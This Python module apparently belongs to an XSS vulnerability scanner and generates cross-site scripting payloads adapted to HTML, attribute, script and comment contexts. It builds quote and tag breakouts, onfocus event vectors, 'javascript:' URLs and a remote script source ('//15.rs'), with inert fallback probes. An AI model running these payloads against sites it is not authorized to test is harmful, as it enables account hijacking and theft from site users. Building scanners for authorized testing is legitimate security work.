"""
Context-aware payload adaptation.

Every reflected parameter value lands in one of four parser contexts:

* ``html``      - HTML text node, markup has to be introduced from scratch
* ``attribute`` - inside a tag attribute, a quote/bracket has to be broken out
* ``script``    - inside a <script> block, JS syntax or the tag has to be broken
* ``comment``   - inside an HTML comment, the comment has to be closed first

``adapt_payloads`` turns the reflection database produced by ``htmlParser`` and
the reflection-efficiency scores produced by ``filterChecker`` into the same
``{confidence: set(payload)}`` mapping the legacy generator returned, plus a
metadata table describing which adaptation strategy was used per reflection.

When a full adaptation is impossible the adapter never silently emits an
executable payload that the filter would break. It degrades to an inert
reflection probe (labelled ``fallback``) so the reflection stays testable and
the failure is visible instead of looking like a confirmed vulnerability.
"""

from core.config import (
    xsschecker,
    knownContexts,
    fillings,
    eFillings,
    lFillings,
    jFillings,
    eventHandlers,
    tags,
    functions,
    fallbackProbes,
    fallbackConfidence,
    fullEfficiency,
    partialEfficiency,
    minBreakerEfficiency,
)
from core.jsContexter import jsContexter
from core.utils import genGen, randomUpper as r, extractScripts

# Adaptation status labels.
FULL = 'full'          # every breaker needed for execution survives untouched
PARTIAL = 'partial'    # some breakers are softened, a syntax-level bypass exists
FALLBACK = 'fallback'  # no executable adaptation possible, inert probe emitted
UNKNOWN = 'unknown'    # the context itself could not be classified


def _markup_vectors(ends, bad_tag=''):
    """Full markup payloads built by the legacy combinatorial generator."""
    return genGen(fillings, eFillings, lFillings,
                  eventHandlers, tags, functions, ends, bad_tag or None)


def _event_vectors(filling_set=fillings):
    """Autofocus/onfocus event vectors usable after an attribute breakout."""
    vectors = set()
    for filling in filling_set:
        for function in functions:
            vector = (filling + r('autofocus') + filling
                      + r('onfocus') + '=' + filling + function)
            vectors.add(vector)
    return vectors


def _score(entry, char, default=0):
    """Reflection efficiency of a control character, defaulting to filtered."""
    return entry['score'].get(char, default)


def _fallback(reason):
    """Build the (vectors, status, reason) tuple for a degraded adaptation."""
    return list(fallbackProbes), FALLBACK, reason


def _adapt_html(entry):
    score = entry['score']
    less = score.get('<', 0)
    great = score.get('>', 0)
    bad_tag = entry['details'].get('badTag', '')
    if less == fullEfficiency and great == fullEfficiency:
        ends = ['//']
        if great == fullEfficiency:
            ends.append('>')
        return _markup_vectors(ends, bad_tag), FULL, \
            'html-markup-injection', 10
    if less >= partialEfficiency and great >= partialEfficiency:
        return (_markup_vectors(['//'], bad_tag), PARTIAL,
                'html-softened-angle-brackets', 8)
    payloads, status, reason = _fallback(
        'angle-brackets-unavailable-in-html-context')
    return payloads, status, reason, fallbackConfidence


def _adapt_generic_attribute(entry, quote):
    score = entry['score']
    quote_eff = _score(entry, quote, fullEfficiency)
    great = score.get('>', 0)
    vectors = []
    if quote_eff == fullEfficiency and great == fullEfficiency:
        ends = ['//', '>']
        for payload in _markup_vectors(ends):
            vectors.append(quote + '>' + payload)
        for event_vector in _event_vectors():
            vectors.append(quote + ' ' + event_vector)
        return vectors, FULL, 'attribute-quote-and-tag-breakout', 9
    if quote_eff == fullEfficiency:
        for event_vector in _event_vectors():
            vectors.append(quote + ' ' + event_vector)
        return vectors, PARTIAL, 'attribute-quote-breakout-only', 8
    if quote_eff >= partialEfficiency:
        for filling in fillings:
            for function in functions:
                vector = ('\\' + quote + filling + r('autofocus') + filling
                          + r('onfocus') + '=' + function + filling
                          + '\\' + quote)
                vectors.append(vector)
        return vectors, PARTIAL, 'attribute-backslash-escaped-quote', 7
    payloads, status, reason = _fallback(
        'quote-breakout-unavailable-in-attribute-context')
    return payloads, status, reason, fallbackConfidence


def _adapt_unquoted_attribute(entry):
    great = entry['score'].get('>', 0)
    if great == fullEfficiency:
        vectors = []
        for payload in _markup_vectors(['//', '>']):
            vectors.append('>' + payload)
        for event_vector in _event_vectors():
            vectors.append(' ' + event_vector)
        return vectors, FULL, 'unquoted-attribute-tag-breakout', 9
    if great >= partialEfficiency:
        return [next(iter(_event_vectors()))], PARTIAL, \
            'unquoted-attribute-softened-tag-breakout', 8
    payloads, status, reason = _fallback(
        'tag-breakout-unavailable-in-unquoted-attribute')
    return payloads, status, reason, fallbackConfidence


def _adapt_event_handler_attribute(entry):
    details = entry['details']
    quote = details.get('quote') or ''
    attribute_value = details.get('value', '')
    closer = jsContexter(attribute_value)
    quote_eff = _score(entry, quote, fullEfficiency) if quote else fullEfficiency
    vectors = []
    for filling in jFillings:
        for function in functions:
            vectors.append(quote + closer + filling + function + '//\\')
    if closer and quote_eff > minBreakerEfficiency:
        for filling in jFillings:
            for function in functions:
                wrapped = '(' + function + ')' if '=' in function else function
                usable_filling = filling if quote else ''
                prefix = '\\' if quote_eff != fullEfficiency else ''
                vectors.append(prefix + quote + closer + usable_filling
                               + wrapped + '//')
        return vectors, FULL, 'event-handler-js-context-breakout', 9
    if closer:
        return vectors, PARTIAL, 'event-handler-softened-quote', 7
    payloads, status, reason = _fallback(
        'js-context-unbreakable-in-event-handler')
    return payloads, status, reason, fallbackConfidence


def _adapt_attribute(entry):
    details = entry['details']
    attr_type = details.get('type', '')
    name = details.get('name', '')
    tag = details.get('tag', '')
    quote = details.get('quote') or ''
    value = details.get('value', '')
    score = entry['score']

    if attr_type == 'value' and name == 'srcdoc':
        if score.get('&lt;', 0) and score.get('&gt;', 0):
            payloads = _markup_vectors(['%26gt;'])
            return ([payload.replace('<', '%26lt;') for payload in payloads],
                    FULL, 'srcdoc-entity-encoded-markup', 9)
        return _adapt_generic_attribute(entry, quote)
    if attr_type == 'value' and name == 'href' and value == xsschecker:
        return ([r('javascript:') + function for function in functions],
                FULL, 'href-javascript-scheme', 10)
    if attr_type == 'value' and name.startswith('on'):
        return _adapt_event_handler_attribute(entry)
    if tag in ('script', 'iframe', 'embed', 'object'):
        if name in ('src', 'iframe', 'embed') and value == xsschecker:
            return (['//15.rs', '\\/\\\\\\/\\15.rs'],
                    FULL, 'scriptable-tag-attribute-remote-source', 10)
        if tag == 'object' and name == 'data' and value == xsschecker:
            return ([r('javascript:') + function for function in functions],
                    FULL, 'object-data-javascript-scheme', 10)
        quote_eff = _score(entry, quote, fullEfficiency)
        if quote and quote_eff == fullEfficiency and score.get('>', 0) == fullEfficiency:
            payloads = _markup_vectors(['//', '>'])
            return ([quote + '>' + r('</script/>') + payload
                     for payload in payloads],
                    FULL, 'script-tag-attribute-breakout', 11)
    if attr_type in ('name', 'flag') or not quote:
        return _adapt_unquoted_attribute(entry)
    return _adapt_generic_attribute(entry, quote)


def _adapt_comment(entry):
    if _score(entry, '-->', 0) == fullEfficiency:
        return (['-->' + payload for payload in _markup_vectors(['//', '>'])],
                FULL, 'comment-close-and-markup-injection', 10)
    if _score(entry, '-->', 0) >= partialEfficiency:
        return (['-->' + fallbackProbes[0]], PARTIAL,
                'comment-close-softened', 8)
    payloads, status, reason = _fallback(
        'comment-close-sequence-unavailable')
    return payloads, status, reason, fallbackConfidence


def _adapt_script(entry, script_text):
    details = entry['details']
    quote = details.get('quote') or ''
    score = entry['score']
    script_eff = score.get('</scRipT/>', 0)
    great = score.get('>', 0)
    quote_eff = _score(entry, quote, fullEfficiency) if quote else fullEfficiency
    closer = jsContexter(script_text) if script_text else ''

    if script_eff == fullEfficiency and great == fullEfficiency:
        return ([r('</script/>') + payload
                 for payload in _markup_vectors(['//', '>'])],
                FULL, 'script-tag-breakout-and-markup-injection', 10)
    if closer:
        vectors = []
        for filling in jFillings:
            for function in functions:
                vectors.append(quote + closer + filling + function + '//\\')
        if quote and quote_eff < fullEfficiency:
            payloads, status, reason = _fallback(
                'script-quote-softened-and-not-breakable')
            return payloads, status, reason, fallbackConfidence
        status = FULL if quote_eff > minBreakerEfficiency else PARTIAL
        bucket = 7 if status == FULL else 6
        return vectors, status, 'script-js-syntax-breakout', bucket
    if quote_eff > minBreakerEfficiency:
        if quote and quote_eff < fullEfficiency:
            payloads, status, reason = _fallback(
                'script-quote-softened-and-not-breakable')
            return payloads, status, reason, fallbackConfidence
        prefix = '' if quote_eff == fullEfficiency else '\\'
        vectors = []
        for filling in jFillings:
            for function in functions:
                wrapped = '(' + function + ')' if '=' in function else function
                usable_filling = filling if quote else ''
                vectors.append(prefix + quote + closer + usable_filling
                               + wrapped + '//')
        return vectors, PARTIAL if prefix else FULL, \
            'script-quote-breakout-without-syntax-closer', 6
    payloads, status, reason = _fallback('script-context-not-breakable')
    return payloads, status, reason, fallbackConfidence


def adapt_payloads(occurences, response):
    """
    Adapt payloads to the injection context of every reflection.

    Returns ``(vectors, metadata)`` where ``vectors`` is the legacy
    ``{1..11: set()}`` mapping and ``metadata`` maps reflection positions to
    the context, adaptation status, strategy and a ``determined`` flag.
    """
    vectors = {level: set() for level in range(1, 12)}
    metadata = {}
    scripts = extractScripts(response)
    script_index = 0

    for position in sorted(occurences):
        entry = occurences[position]
        context = entry.get('context')
        if context not in knownContexts:
            context = 'unknown'

        determined = context != 'unknown'
        if determined:
            if context == 'html':
                payloads, status, strategy, bucket = _adapt_html(entry)
            elif context == 'attribute':
                payloads, status, strategy, bucket = _adapt_attribute(entry)
            elif context == 'comment':
                payloads, status, strategy, bucket = _adapt_comment(entry)
            else:
                try:
                    script_text = scripts[script_index]
                except IndexError:
                    script_text = scripts[0] if scripts else ''
                payloads, status, strategy, bucket = _adapt_script(
                    entry, script_text)
                script_index += 1
        else:
            payloads, status, strategy = (
                list(fallbackProbes), UNKNOWN,
                entry.get('details', {}).get('reason', 'context-not-classifiable'))
            bucket = fallbackConfidence
        for payload in payloads:
            vectors[bucket].add(payload)
        metadata[position] = {
            'context': context,
            'determined': determined,
            'status': status,
            'strategy': strategy,
            'bucket': bucket,
            'payload_count': len(payloads),
        }
    return vectors, metadata
